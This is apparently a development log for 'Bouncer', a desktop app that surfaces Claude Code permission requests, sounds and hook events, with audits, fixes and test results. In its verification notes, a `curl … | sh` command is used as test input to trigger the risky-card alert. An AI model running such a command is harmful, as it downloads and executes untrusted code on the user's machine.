   `SessionEnd`, `UserPromptSubmit`, `PreToolUse`, `PostToolUse`,
   `PermissionRequest`, `Notification`, `Stop`; Claude Code reports a failed
   tool in `PostToolUseFailure`, which we don't install. Adding it changes
   what's written into `~/.claude/settings.json` (an install change).
   **Decided (Charan, 2026-10-06): add it**, with these rules:
   - `install-hooks` shows it in the diff and asks, as now;
     `uninstall-hooks` removes it.
   - A real fixture from a failing command in the playground, user name
     replaced by `dev`.
   - Its error text is never stored or shown unredacted: the log keeps only
     "failed", the island only a short redacted label.
   - Fire-and-forget like the other events: never waits, never answers.
   - Older installs just don't hear the trombone until `install-hooks` is
     re-run; nothing breaks.

   Recorded (2.1.291, `claude-code-2.1.291-PostToolUseFailure-Bash.json`):
   `tool_name`, `tool_input`, `tool_use_id`, `error` (the error text: "Exit
   code 1" plus the command's stderr), `is_interrupt`, `duration_ms`. A call
   refused by a deny rule sends no `PostToolUseFailure` (only its
   `PreToolUse`), so a denial never plays the trombone. Done that way: the
   relay drops `error` with `tool_response` (it never leaves the relay); the
   step gets the tag "failed" in the island (the label is the step, already
   redacted); the log entry's `how` is "failed"; a failure for a card still
   up clears it, like `PostToolUse`. Still to settle with the sound:
   `is_interrupt: true` (Esc) is the user's own stop, so it shouldn't play
   the trombone. The lowest Claude Code version that knows the event isn't
   confirmed (the changelog doesn't name it; it exists in 2.1.288 and
   2.1.291).
5. **Defaults (Charan, 2026-10-06).** On: needs you, risky, done, tool
   failed, welcome back, launch. Off, each turned on in Settings: new
   session, allowed, denied, always allow, auto-allowed, poke, dizzy,
   paused, resumed, auto on, history wiped. (Auto-allowed fires on every
   tool call in auto mode; tool failed can be frequent, but Charan wants it
   on.)
6. **Launch vs the quiet first view.** The greeting runs on the first view
   (`greetUntil`), which is the app's launch. The "yo!" plays on the first
   view; every other first-view sound stays quiet, as now. A reload in dev
   replays it (prod has no reload). **Charan, 2026-10-06:** it follows the
   same rules as every other sound: muted when Sound is off, silent when
   paused. Then (after Verify): it plays at launch whenever Sound is on,
   with or without the greeting, so also with reduced motion (reduced
   motion is about movement, not sound).
7. **Priority when two fire together:** risky, then needs you, then the
   rest; only one plays. The 2-s repeat drop stays; "longest sound" becomes
   the longest in the pack (checked by a test over the recipes, ≤ 1 s).
8. **Paused:** the snore is the pause itself; after it nothing plays until
   resumed (the "bip-bip" is the resume).
9. **Storage:** `preferences.json` gains `volume` (0–100, default 50),
   `style` (`soft` default / `playful`) and `sounds` (name → on / off,
   known names only); `sound` stays the master switch. Unknown or
   out-of-range values give the default, same checked atomic write.

Threats:

| Threat | Fix |
| --- | --- |
| A fun sound masks a risky alert | One sound at a time, risky > needs > rest; alarms keep their buzz and play 5 dB above the rest in Soft |
| Sound spam with many sessions | 2-s repeat drop; frequent events off by default; one at a time |
| Loud surprise | Volume capped (100% = today's level ×2), default 50% |
| Idle CPU / battery | Context suspended after each sound (unchanged) |
| A tampered `preferences.json` | Known names and values only, volume clamped; never security policy |
| Copying sounds | All synthesized from code written here; nothing sampled or copied |

Done when:

- [x] Listen-and-pick board in the prototype: every sound × Soft / Playful,
  each playable, keep / change per cell, a wipe sound picked; every sound
  a keep (Charan, 2026-10-06: all 34 keep, the broom "swish" (C) for
  history wiped; prototype v0.15 records the picks)
- [x] Charan's calls: `PostToolUseFailure` added (rules above); launch
  "yo!" muted with Sound off and silent when paused
- [x] `PostToolUseFailure`: in install / uninstall (diff, confirm, removed
  cleanly, an old install gains only it), fixture recorded, `error` dropped
  in the relay, log `how` "failed", island tag "failed", fire-and-forget
  (fixture relayed silently)
- [x] The app plays the picked pack: style, volume, per-sound on / off in
  Settings, saved in `preferences.json` (live, see Verify)
- [x] Rules hold: one at a time (an alarm cuts a lighter sound), risky >
  needs > rest, 2-s repeat drop, quiet while paused but the snore, six on
  by default, context suspended after each sound
- [x] Tests: recipes ≤ 1 s, the pack equals `preferences.json`'s list,
  priority, repeat drop, gates, prefs parsing, Esc isn't a failure (the
  app's recipes checked equal to the prototype's once, by hand)
- [x] fmt, clippy, tests green locally and in CI; gitleaks rules checked
  (local green: 150 Rust + 51 frontend)

Implement (2026-10-06):

- `src/pack.ts`: the 17 picked recipes and the synth (oscillators,
  filtered noise, envelopes), ported from the board. Checked equal to the
  prototype's recipes once, part by part (2026-10-06); not kept as a test,
  since reading them means evaluating the prototype's script, which the
  no-HTML-sinks guard rightly forbids under `src/`.
- Loudness: each sound in each style is rendered offline once, on first
  use, and played at the gain that brings it to one RMS (alarms +2 dB, the
  rest of Soft −3 dB, the click −6 dB); peaks capped so 100% never clips.
  Volume 50% = that level.
- `src/sound.ts`: `cue` covers launch (first view, only with the greeting),
  paused / resumed (transitions), new card, a session newly asking, a failed
  tool call (the session's new `failed` count), done, new session, the away
  summary, the auto-allowed flash (not "Rules changed"). Clicks play
  directly: Allow / Deny (once the backend took the answer), "Always allow"
  added, auto on, history wiped, poke / dizzy. `play` checks Sound, the
  sound's switch and paused itself.
- Backend: `Event.interrupted` from `is_interrupt`; Esc is not a failure
  (no tag, no count, the log keeps no "failed"); each session's `failed`
  count in the view.
- `preferences.json`: `style`, `volume`, `sounds` (all 17 named); a bitmask
  inside; unknown names and values ignored when read; `set_prefs` refuses
  an unknown size / style / sound or a volume over 100.
- Settings: Sound style (Soft / Playful), Volume (saved when let go), and
  "Which sounds" with one switch each; focus stays on the slider or switch
  after the re-render.

Verify (2026-10-06, Windows, debug app built to a scratch target, own pipe,
rules folder and WebView2 folder, Vite started for it; a test-only spy over
the debug port logged every sound that reached the speakers by its first
pitches; events through the scratch relay):

- Launch: "yo!" once on the first view; the audio context suspended after.
- Defaults: new session silent (off); a failed `cat` → trombone; Esc
  (`is_interrupt: true`) → silence; a card → needs you; Deny → silence
  (off); a `curl … | sh` card → risky; "done" after a turn with work.
- Everything on, Playful, 100%: a card → needs you at ~2× the gain; Allow →
  allowed; a click on Bouncer → boing; a new session → chime.
- Sound off: a new card → silence. `set_prefs` refused "retro", 101 and an
  unknown sound name.
- The failed step shows the red "failed" tag in session detail.
- Settings (page screenshots): style, volume, "Which sounds · 6 of 17 on",
  as the prototype. Keyboard: Space on a switch toggles it and keeps focus
  (7 of 17), arrows move the volume 5 at a time and keep focus;
  `preferences.json` written as expected.
- Idle CPU, settled hidden strip, app + WebView2, 60 s: 484 ms (0.81%),
  audio service 0 ms; the context is suspended between sounds.
- Not by me: pause / resume (tray only), and how it all sounds.
- Diff reread: no HTML sinks; labels are our constants via `textContent`;
  the error text never leaves the relay. The no-HTML-sinks guard caught a
  `new Function` in my first parity test; that test was removed and the
  removal folded into the commit that added it (Charan), so every commit
  on the branch passes the full Rust and frontend tests (run on each).
- Noticed, not 5d: a card whose relay was killed stays up until its wait
  runs out (110 s).

Manual checks (Charan, 2026-10-07, Claude Code 2.1.292, Windows):

- [x] Listen in the app: a card (needs you), `curl … | sh` (risky), a
  finished session (done), `cat` of a missing file (sad trombone): all
  good
- [x] Pause and resume from the tray, with those two sounds turned on
- [x] Sound off, then a card: silence
- Found: in Settings, turning a sound on or off further down the "Which
  sounds" list jumped the list back to the top. The island is rebuilt on
  every change and its scroll box started at 0. Fixed: `render()` keeps
  the scroll position when the same screen (or the same card) is drawn
  again; a new screen or card still starts at the top. Checked on a test
  instance: scrolled to Paused (450 px), two clicks and a Space press, the
  list stayed at 450 px with focus kept; reopening Settings starts at the
  top.
- Found: the yellow focus ring stayed on the island's Close button while
  another window (Claude) had the keyboard. Cause: in WebView2 the page
  always thinks it has focus (`document.hasFocus()` true with Windows
  Terminal in front), so `render()` kept putting focus back after every
  re-render, and the ring is drawn for any focused element; the window's
  `blur` never fires either (a first fix on it didn't work). Windows also
  reports a focus-in at launch while another app is in front, so only the
  backend's own record is trusted: the island has the keyboard from
  `take_keyboard` (gear, tray) until a focus-out or Esc, sent to the page
  as `view.keyboard`. Without it, `render()` lets go of focus and the CSS
  draws no ring (the browser's default one included); with it, focus is
  restored as before, and Deny gets it when the keyboard arrives with a
  card up. Checked on a test instance (no OS focus taken): Close focused,
  then a re-render → nothing focused, no ring; Close focused with no
  re-render → no ring; with the keyboard (class set by hand) → yellow
  ring. Needs Charan: gear / tray → keyboard → ring, then click away.
- Found (Charan, 2026-10-07, second round): (1) a white area beside the
  island's top; (2) with no sessions the idle pill couldn't open the island,
  so Settings was unreachable; (3) the ring on the pill was cut off; and
  asked for every keyboard / focus path checked. Fixed: the pill always
  opens the island ("No sessions yet" and the gear); the ring is drawn
  inside each control's edge (`outline-offset: -2px`), so no edge can cut
  it; a keyboard change only tells the page (no window re-layout). Found by
  the matrix and fixed: Tab skipped the volume and "Which sounds" and could
  land on switches hidden in the closed list; opening a session's detail by
  keyboard left focus nowhere; when the keyboard arrives, focus goes to the
  first control (Deny with a card up).
- (1) reproduced with Charan's steps (2026-10-07): Settings by the gear,
  Tab down, then click another window → a pale band (~22 px) across the
  window's width behind the island's top, staying. Cause: Tao keeps the
  caption style on an undecorated top-level window (hiding it another way),
  and the default handling of `WM_NCACTIVATE` paints the inactive caption
  when the window loses activation; the transparent margin shows it. Not
  the page, and not the frame refresh alone (tried on a never-focused
  window). Root fix, no repaint workaround: a window subclass in
  `region.rs` passes every message on, `WM_NCACTIVATE` with lParam -1
  (Windows then doesn't repaint the non-client area; Tao still sees the
  focus change). If it can't be set up, nothing changes. Before / after
  captures over a black backdrop: band with the old build, none with the
  new; the ring still goes when the window loses the keyboard.
- Found (Charan): after dragging the island to another screen, closing it
  put the wake strip back on the main screen (opening brought the island
  back to the moved spot). The hidden strip always used the primary
  monitor's top centre. Now it's on the screen the island is on, at its top
  edge right above the island; at launch the main screen (the spot is never
  saved). Checked on one monitor (same code path): moved to x=20, closed →
  strip stayed above it (old build: jumped to the top centre); reopened at
  the moved spot. Needs Charan with two screens.
- Found (Charan, third round): (a) clicking back into the island after
  another window had the keyboard didn't give it back, so Tab went to the
  other window; (b) moving the open island and closing it with × sent the
  strip back to the main screen (going through Settings didn't): the drag
  was only noticed while the island stayed shown, and × hid it in the same
  layout; (c) a thin line beside the island's top. Fixed (a): a click on
  the open island takes the keyboard (the pill only opens it); (b): the
  drag is noticed on the layout that hides it too. Checked on a test
  instance at the top-centre spot with real clicks: clicked back on the
  island's title → window in front, keyboard back, focus on the first
  control, Tab moves on; × right after a move → strip stayed at the moved
  spot. (c) not reproduced on the current build with Charan's steps (gear,
  sounds list open, Tab, click away, click back): no bright pixel beside
  the island's top in any capture.
- Found (Charan, fourth round): with another window holding the keyboard,
  the first click on ×, the gear, a switch, Deny or Allow only gave Bouncer
  the keyboard; a second click was needed. Cause (`57b3c1c`): pressing the
  mouse asked for the keyboard, the backend sent a new view and the island
  was rebuilt before the button was released, so the click had no target.
  Fixed (`cd42ca5`): when only the keyboard state changes, nothing is
  rebuilt (only the ring class and focus), so the pressed button stays.
- End-to-end with real clicks (2026-10-07, test instance over a black
  backdrop, every first-click case starting with a real click on another
  window so Bouncer doesn't hold the keyboard; Allow before the arm clicked
  by a pre-warmed clicker 231 ms after the card appeared):

  | Check | Result |
  | --- | --- |
  | Launch: strip at the main screen's top centre | pass |
  | Pill click opens the list, first click | pass |
  | × on the list: one click closes | pass |
  | Gear: one click opens Settings | pass |
  | Settings switch: one click flips it | pass |
  | × on Settings: one click closes it | pass |
  | Card armed: one click on Deny denies (relay printed deny) | pass |
  | Card armed: one click on Allow once allows (relay printed allow) | pass |
  | Card before 600 ms: a click on Allow doesn't allow (no answer; Deny then gave deny) | pass |
  | Focus never lands on Allow by itself (Deny after the early click) | pass |
  | Strip after a drag and close: above where the island was (centre 398 = island centre) | pass |
  | No line after launch / after the pill click | pass |
  | No line after the first drag after launch | **fail**: follow-up |

- The line: 1 px, #EAEAEA, 30 px below the window's top, across the whole
  window region beside the island; only after the window's first
  activation after launch, by a drag (a second drag, or a drag after other
  activations, leaves none). The page doesn't draw it (its own render is
  clean outside the island). Not `WM_NCACTIVATE` (already lParam -1), not
  `WM_NCPAINT` (swallowed: still there), not DWM non-client rendering
  (`DWMNCRP_DISABLED`: still there); both experiments reverted. Its own PR
  after #14 (Charan, 2026-10-07).

Keyboard / focus matrix (2026-10-07, test instance beside Charan's dev app,
keys sent to the page over the debug port, real clicks only on the test
window and a black backdrop; screenshots per state):

| State | Tab / Shift+Tab, stays in | Ring whole | Enter / Space | Esc | Click away | Focus lands |
| --- | --- | --- | --- | --- | --- | --- |
| No sessions | pass (gear ↔ ×) | pass | pass: pill opens; gear → Settings; × closes | pass | — | gear |
| Idle pill | n/a (not a stop) | n/a | pass: click opens the list | n/a | — | n/a |
| Session list | pass (rows, gear, ×) | pass | pass: row → detail | pass | — | first row |
| Session detail | pass | pass | pass: × → list | pass | — | × (fixed) |
| Settings | pass (28 stops) | pass, on screen too | pass: switches, style, list, volume | pass | pass (real click) | Small (real gear click) |
| Auto-allow confirm | pass | pass | pass: Enter never turns on; Esc closes it only | n/a | — | Cancel |
| Normal card | pass | pass | pass: Enter on Allow never approves; Deny denies | pass (card stays) | — | Deny |
| Risky card | pass | pass | pass: no Always allow, Deny filled | pass | — | Deny |
| Two cards | pass | pass | pass: next card's Deny | pass | — | Deny |
| Away summary | pass | pass | — | pass | — | first row |
| Paused | by hand (tray only) | | | | | |
| Open from the tray | by hand (two Bouncer icons in the tray) | | | | | |

- [ ] Settings by keyboard and with a screen reader
- [x] Launch with reduced motion: Charan, 2026-10-06: the "yo!" plays
  anyway (whenever Sound is on); changed

## Relay disconnect fix (after 5d, before 6)

Charan, 2026-10-06. Its own small PR, right after 5d is merged. Found in
5d's Verify: a card whose relay is gone (Claude Code killed the hook, or
the user answered in the terminal and the hook was stopped) stays in the
island until its wait runs out (110 s).

- When a relay's connection closes before its card is answered, drop the
  card at once. No answer is sent (nobody is listening; Claude Code
  already asks in its terminal). The session shows "asked in terminal" /
  "answered in terminal" as today.
- Never the other way round: a card is never answered, armed or moved
  because of a disconnect; an answer that races the close is simply not
  delivered.
- A test: a permission request whose client closes mid-wait leaves the
  queue well before the wait (e.g. under 1 s), and nothing is written back.
- Audit to settle: how the waiting connection notices the close on both
  ends (Windows pipe: a read returning broken pipe / EOF; macOS socket:
  EOF), without a busy loop and without changing the relay; and which
  history tag the session gets.

### Relay disconnect audit (2026-10-07)

Sources: `ipc.rs` (`handle`, both servers), `approvals.rs` (`Desk::handle`,
`take`, `drop_stale`), the relay's `talk`, `crates/relay/tests/relay.rs`.

- Today a waiting card ends only by an answer, a stale-card event
  (PostToolUse of the same call, Stop, a new prompt, the session's end) or
  the 110 s wait. A relay that's gone isn't noticed.
- Removing a card from the queue already wakes its waiter at once with no
  answer (its channel's sender is dropped): that's how stale cards leave.
  So the fix is only noticing the hang-up while waiting.
- Noticing it: the waiting thread is the connection's own thread, which
  later writes the answer. A blocking read in another thread would hold up
  that write on Windows (synchronous pipe I/O on one handle is serialized),
  so the check is non-blocking and made by the waiting thread: Windows
  `PeekNamedPipe` (fails once the client is gone), macOS a non-blocking
  `peek` (0 bytes = closed). The desk waits in 200 ms slices and checks
  between them; no busy loop, nothing runs while no card is up.
- The handler gets the event and that check (`Handler` changes; the relay
  doesn't). Any check failure counts as gone: the card leaves with no
  answer, so Claude Code's own prompt decides (fail safe).
- A gone relay ends the card as "answered in terminal" (the relay only
  closes early when Claude Code stops the hook). The session's status
  after it: settled by the playground check below.
- To check with a real session (Charan): with the card up, answer No (and
  separately Yes) in Claude Code's own prompt. Does Claude Code stop the
  relay? If yes: the card leaves at once, "answered in terminal", Idle
  after a No, working after a Yes; a recorded fixture and a test. If no:
  logged next to the Phase 4 limit. A No after the card already timed out
  stays as it is ("Waiting in terminal" after 2 minutes).

| Threat | Fix |
| --- | --- |
| A live relay's card dropped by mistake | Only a failed peek / EOF counts; no answer is ever sent for it (Claude Code asks) |
| The check delays a real answer | Same thread, non-blocking; an answer wakes the waiter at once as before |
| Idle CPU | Checks only while a card waits, 5 a second |

Done when:

- [x] Killing the relay mid-request: the card leaves within a second, the
  step reads "answered in terminal", nothing is answered (test: 203 ms)
- [x] Answers still reach the relay as before (existing tests; real clicks)
- [x] Playground: No / Yes in Claude Code's prompt with the card up
  (fixtures + tests)
- [x] fmt, clippy, tests green locally and in CI (Windows and macOS: the
  macOS job runs the kill test against the socket check); gitleaks rules
  checked (local: 155 Rust + 51 frontend)

Playground (Charan, 2026-10-07, Claude Code 2.1.293): with the card up, No
and Yes in Claude Code's own prompt (keyboard and mouse) both made the card
leave at once: Claude Code stops the hook, so the relay hangs up. Recorded:
after a No, nothing more comes for that tool (no PostToolUse, no Stop; a
`permission_prompt` Notification, then nothing until the next prompt);
after a Yes, the tool's PostToolUse and then Stop. Two problems in that
first build: after a No the session still read "Running mkdir test-no", and
the No and the Yes looked the same (a green check, "answered in terminal").

Fixed: the step settles in three words, never "denied" (Bouncer can't tell
a No from a Yes until something runs):

- the relay hangs up → "answered in terminal", a neutral icon (grey ring);
  the session counts as working meanwhile;
- the same call's PostToolUse comes → "allowed in terminal", green check;
- nothing for it within 5 s (the 2-s tick: 5–7 s), or the next prompt / Stop
  first → "not run (answered in terminal)", grey dash; the session is idle
  and reads "Waiting for you", not "Running".

A long command allowed in the terminal only reports when it ends: shown
"not run" at 5 s, it turns "allowed in terminal" when its PostToolUse comes
(until the next prompt). A card already timed out and answered No later
stays as before ("Waiting in terminal" after 2 minutes). Fixtures:
`claude-code-2.1.293-no-in-terminal.jsonl`, `-yes-in-terminal.jsonl`.

Real clicks (2026-10-07, test instance beside Charan's dev app, black
backdrop, the guard as before):

| Check | Result |
| --- | --- |
| Allow from the island answers the card (relay: allow) | pass |
| Deny from the island answers the card (relay: deny) | pass |
| Two cards: one relay hangs up → only that card leaves (130 ms) | pass |
| …the other card still answers (relay: deny) | pass |
| Live relay never dropped: card up at 30, 60, 90 s | pass |
| The wait still ends in the terminal: relay ended at 100.1 s, nothing printed, logged "asked in terminal" (the wait is 100 s: the relay's 110 s budget minus 10, unchanged) | pass |
| Auto-allowed request: no card, allowed in 21 ms | pass |
| Paused requests | unchanged path (returns before any wait); unit test; tray only, not clicked |
| Idle CPU, no card, 60 s: 0.31%; the check only runs while a card waits (with one: the app process 31 ms in 30 s) | pass |

Found, not this PR: with a card up the WebView uses about half a core
(15 s of CPU in 30 s): the waiting card's animations, drawn every frame.

## Line after the first drag (after the relay fix, before 6)

Charan, 2026-10-07. Its own small PR from the 5d finding above: a 1-px
light line beside the island after the first drag after launch. Same
native-code rules: only in `region.rs`, fail safe. In the same PR, a
separate commit: a step whose tool failed got the green check.

### Line audit (2026-10-07)

Sources: `region.rs` (`no_caption`, the subclass), Tao's window
procedure (undecorated windows keep `WS_CAPTION`), the 5d findings.

Reproduced on a fresh test instance (black backdrop, real clicks): pill,
then drag the title. The line is at window y 30 in every run (2 of 2 today
plus the 5d runs), whatever row the drag grabs (y 30 and y 38: still
y 30), so it belongs to the window, not the cursor. Window, client and the
WebView's child windows have the same rect before and after the drag
(window tree dumped both times), so it isn't a misplaced child. It clears
when the island re-lays out (a new region).

Cause: the window keeps `WS_CAPTION` (style `14C80000`), and y 30 is that
hidden caption's height. The first mouse-down on it (the drag's
`WM_NCLBUTTONDOWN`) makes the visual-styles engine paint the caption and
frame itself with two undocumented messages, `WM_NCUAHDRAWCAPTION` (0xAE)
and `WM_NCUAHDRAWFRAME` (0xAF), not `WM_NCPAINT`. That explains why
swallowing `WM_NCPAINT` and disabling DWM non-client rendering did
nothing. Its bottom edge lands in the transparent margin. Proof: answering
both messages with 0 in the existing subclass removes the line (3 of 3
fresh launches, 0 light pixels); the same runs without it showed the line
every time.
Chromium answers the same two messages the same way for its frameless
windows.

| Threat | Fix |
| --- | --- |
| Something else stops drawing | Only those two messages; the window has no visible caption or frame to draw |
| Drag or activation breaks | Hit-testing and the move loop are other messages, unchanged (drag checked) |
| Setup fails | As before: no subclass, nothing changes (the line can come back, nothing else) |

Done when:

- [x] Fresh launch → pill → first drag: no line (3 of 3; before: every run)
- [x] A later drag: no line; the drag still moves the window
- [x] The white band after losing the keyboard stays fixed (0 light pixels)
- [x] A failed step gets its own amber warning icon, never the green
  check (frontend test; prototype v0.18)
- [x] fmt, clippy, tests green locally and in CI; gitleaks rules checked
  (local: 156 Rust + 52 frontend)

## Card CPU (after the cleanup, before 6)

Charan, 2026-10-08. Found in #15: with a card up the WebView used about
half a core. Audit first, measure before and after (60 s, card up), keep
the look the same, honour reduced motion.

### Card CPU audit (2026-10-08)

Sources: `ball.ts` (frame loop, `draw`), `motion.ts` (`moving`, `pose`),
`styles.css` (animations). Measured on the test instance (Intel HD 620,
GPU compositing on), CPU of the app and its WebView2 processes.

- What redraws: Bouncer's frame loop. `moving()` is always true for the
  working, needs-you, risky and dance moods, so `requestAnimationFrame`
  runs at 60 Hz the whole time (needs-you even between its hops). CSS
  animations are not it: the arm bar is one-shot, the spinner only shows
  in the detail view, the caret steps once a second.
- Why it costs so much: `draw` set SVG `transform` attributes, which makes
  Chromium lay the SVG out again every frame (1,312 layouts in 20 s), then
  repaint and recomposite. Moving those to CSS transforms on the same SVG
  children changes nothing (still a layout each frame).
- The floor: in this transparent window any 60 fps change costs about 25%
  of a core in the GPU process, even a 4-px compositor-only box; driven
  from `requestAnimationFrame`, about 46% in all. Under it only by drawing
  fewer frames, which changes how smooth he moves (not done; Charan's
  call).
- Fix: three stacked SVG boxes with the same viewBox (shadow, body, the
  "z" and "!"). The body and the shadow are HTML boxes on their own
  compositor layers (`will-change`), moved with CSS transforms about the
  same points (16, 29) and (16, 30); the face's in-SVG transforms change
  only when he looks, blinks or gets dizzy. Every write is skipped when
  its value hasn't changed. No layout per frame (4 in 20 s).

| Case (60 s) | Before | After |
| --- | --- | --- |
| Working, no card | 71.8% of a core | 45.3% |
| Normal card (needs you) | 64.3% | 43.3% |
| Risky card | 59.0% | 44.4% |
| Card, reduced motion | 0.65% | 0.34% |
| (Option, not done: 30 fps, normal card) | | 28.9% |

Look: a frozen copy of live frames beside the old single-SVG drawing of
the same pose, compared pixel by pixel. Same place at the best alignment
(offset 0) in every frame, rotated "done" hops included; at rest the same
to the eye (mean difference 6 of 765 per lit pixel). Frames where he is
stretched or tilted are a touch softer at the 26-px size (a layer is
resampled, not redrawn: mean 30 of 765), the same at 72 px.

| Threat | Fix |
| --- | --- |
| He looks different | Same points and units (test reads the origins from styles.css); pixel comparison above |
| Reduced motion | Unchanged path: no frames, the still pose (checked: holds still) |
| Clicks and looking break | The click and the cursor use the wrapper (checked: squish, no island open; looks at the cursor) |

Done when:

- [x] No layout per frame while he moves (1,312 → 4 in 20 s)
- [x] Card up 60 s: CPU before and after measured (table)
- [x] Same look: pixel comparison; reduced motion still
- [x] fmt, clippy, tests green locally and in CI; gitleaks rules checked
  (local: 158 Rust + 53 frontend)

## Motion budget (after card CPU, before 6)

Charan, 2026-10-08: 45% of a core while a session just works is too much
for an app that runs for hours. Bouncer moves in short bursts, then holds
still, so the frame loop is stopped most of the time. Targets (60 s, app +
WebView): working with no card under 5%, card up under 8%, idle under 1%.

### Motion budget audit (2026-10-08)

Sources: `motion.ts` (`moving`, `step`, `pose`), `ball.ts` (frame loop,
timers, cursor), `styles.css` (every `animation`).

- The loop runs while `moving()` is true; working, needs you and risky
  made it true forever (dance too: unused until Phase 8, left as it is).
- Infinite CSS: the current step's spinner and the code pane's caret.
  The arm bar runs once; the pill and the focus ring have no animation.
- Fix (all in `motion.ts`, tested without a DOM): a new mood moves for a
  burst (working two jumps, needs you one pair of hops, risky one puff,
  idle one breath; done and the greeting end by themselves), then
  `moving()` is false and the pose holds. `gesture()` gives one small
  hop (working, 4 units), one hop (needs you) or one 0.9-s puff (risky);
  `ball.ts` calls it every 8–12 s. A settled squash spring snaps to rest,
  so a stopped loop stays stopped. He looks at the cursor only within
  120 px, so the look eases once and stops. Spinner: 3 turns; caret: 4
  blinks. Reduced motion: unchanged (no frames, no gestures, the still
  pose). Prototype v0.19 matches (Build spec: Motion).

| Case (60 s) | Before (main, v0.5.8) | After |
| --- | --- | --- |
| Working, no card | 41.2% of a core | 4.0% (3.6 / 4.3 / 4.2) |
| Normal card (needs you) | 37.7% | 4.7% (4.7 / 4.6) |
| Risky card | 37.8% | 4.7% |
| Idle | 3.9% | 0.5% |
| Card, reduced motion | 0.3% | 0.3% |

| Threat | Fix |
| --- | --- |
| A card goes unnoticed | It still hops (a pair) or puffs when it appears; the sound and the "!" are unchanged; then a hop every 8–12 s |
| The loop restarts by itself | Spring snaps to rest; test: still after the burst, and time passing changes nothing |
| Reduced motion | Same path as before: no frames, no gestures |

Done when:

- [x] Each mood: one burst, then the loop stops (test)
- [x] Gestures under ~1 s, loop stopped in between (test; CPU table)
- [x] No CSS animation left running forever on the island
- [x] Targets met: working 4.0% (< 5), card 4.7% (< 8), idle 0.5% (< 1)
- [x] fmt, clippy, tests green locally and in CI; gitleaks rules checked
  (local: 158 Rust + 56 frontend)

Hand check of #19 (2026-10-08, test instance and black backdrop, real
cursor and clicks behind the guard). "Loop ran" = seconds with frames
(style recalcs > 10 that second):

| Check | Result |
| --- | --- |
| Working: one burst, then still, a gesture every 8–12 s | `##..#........#.........#........##......` (7 of 40 s); 4.2% of a core over 60 s |
| A card: hops on arrival, then every 8–12 s | `##..#......##.........#.......` (6 of 30 s); 2.4% over 60 s |
| Cursor within 120 px | 95 recalcs while it moved (1.2 s), 29 easing in the next 1 s, 0 in the 2 s after: loop stopped |
| Long step (`ping -n 30 localhost`) | turned 2.4 s, then stuck as a still ring: looked frozen |

Fixed: after its three turns the spinner settles into a still "running"
mark (sun disc, three dots; at once under reduced motion; prototype v0.20).
The first try named its keyframes `running`, a CSS keyword (the play
state), so it never ran; found by this check, now guarded by the test. On
the rerun (real clicks): settled at 2.4 s, still afterwards.

## Regression gate (after the motion budget, before 6)

Charan, 2026-10-08: every scenario Bouncer supports listed and proven, so
nothing breaks going forward. The list is `docs/TESTS.md`; CI runs every
automated row on Windows and macOS and `scripts/check-tests.mjs` fails a PR
whose table names a test that doesn't exist.

### Regression gate audit (2026-10-08)

Mapped the 159 Rust and 57 frontend tests to the scenarios. Unproven:
the app dying with a card up, the wait budgets' order, re-install from a
new place, a dropped session coming back, install touching only its
target, two cards from one session, the CSP and the window's commands, a
burst of simultaneous hooks, a second launch. Each got a test; the real-
click rows were run on the test instance. Three bugs, each shown failing
first, then fixed in its own commit (a fourth came from review):

1. **Events lost in a burst of hooks** (the flaky
   `two_sessions_stream_while_one_waits_for_a_decision`). Cause: a
   fire-and-forget relay exited right after writing; the app checks who
   sent an event before reading it, and when the relay was already gone the
   event was lost. Under load the app's thread starts later, so it was
   flaky (1 in 20 under full CPU load). A new test sends 32 relays at once:
   26–31 of 32 arrived (3 in 6 runs failed, still missing after 5 s). Fix:
   the relay waits for the app to close the connection (bounded by its
   2-s fire-and-forget budget); 0 in 20 failed after, full suite 5 times
   clean. No timeout raised.
2. **A second launch stayed as a dead island**: the pipe was taken, so it
   logged a line and kept a second island and tray icon that never heard
   anything. Shown on the test instance (main's build: still running after
   8 s). Fix: if the endpoint is taken by this user's Bouncer, the second
   launch quits at once; the first keeps working (checked).
3. **An empty away summary**: sessions that only started or stopped opened
   "While you were away" with all zeros. Fix: no tool call and no request
   means no summary (test).

4. **The tray wiped history in one click** (Charan, after review): its
   "Wipe history" deleted at once, no confirm, beside Pause and Quit. Now
   "Wipe history…" opens Settings at its existing confirm (Cancel first,
   the armed "Delete history"); the only wipe is that button. Tests: one
   wipe path in the app (it fails with a second one), and the page's wipe
   only on the armed button; checked on the test instance (page-level);
   the tray click itself is hand check 2.

Decided (Charan, 2026-10-08): the live island keeps showing commands
exactly as sent, secrets included (you approve what you see; nothing is
written; the log and the away summary are redacted). `docs/TESTS.md` L5.

Done when:

- [x] `docs/TESTS.md`: 83 scenarios, 74 automated in CI, 5 real-click only
  (run 2026-10-08), 2 hand checks (passed 2026-10-08, Charan); Narrator and
  M3 (a real Mac) wait for Phase 9
- [x] Every row with no proof got a test, or a real-click run, or a hand check
- [x] CI checks every named test exists, on Windows and macOS
- [x] The flaky relay test: cause found, shown failing, fixed without
  raising a timeout
- [x] fmt, clippy, tests green locally and in CI; gitleaks rules checked
  (local: 168 Rust + 57 frontend; CI: 172 Rust on macOS, the gate on both)

## Phase 6 — Chat in the island (~1.5 weeks)

- **Audit:** Claude Code's headless mode (`claude -p`): flags, output formats,
  session reuse, permission modes, how it authenticates (the user's own login, no
  API key, $0); which hooks fire in a headless session (Bouncer's own hooks will
  see it); how to cancel and time out a run.
- **Implement:** a chat panel in the island; each message runs the user's local
  `claude -p` as a child process (exec form, no shell, prompt on stdin, never in
  argv); streamed answer shown with `textContent`; locked-down tool permissions
  for chat runs; cancel button; clear "this runs your Claude Code" note.
  (The audit below replaces the details: one live process per chat.)
- **Model picker** (Charan, 2026-10-03): chooses the model for chat runs,
  passed with `claude -p`'s model option (exact flag confirmed in the Audit),
  from a fixed list, never free text into argv. Default: the user's own
  Claude Code default (no model flag). Bouncer never changes the model of a
  user's Claude Code session or their Claude Code settings.
- **Test:** prompt with shell metacharacters stays literal; hostile model output
  renders inert; cancel and timeout kill the child; `claude` missing → clear message.
- **Verify:** Bouncer itself makes no network calls; no API key read or stored;
  chat history kept only if the user opts in, redacted like the activity log.

### Phase 6 audit (2026-10-08, decisions 2026-10-09)

Checked on Claude Code 2.1.295 (the npm install's native `claude.exe`) against
`claude --help`, the CLI reference, the headless, sessions and env-vars docs,
and five real runs in `../bouncer-playground` and an empty scratch folder
(read-only tools, Haiku, then one run with no `--model`; this session's own
`CLAUDE_*` variables removed first).

**Plan corrections**

- "Its requests still go through Bouncer" is wrong. With the locked flags
  below a chat run reads no settings files, so no hooks fire (none were
  recorded) and nothing ever prompts: what it may not do is denied by Claude
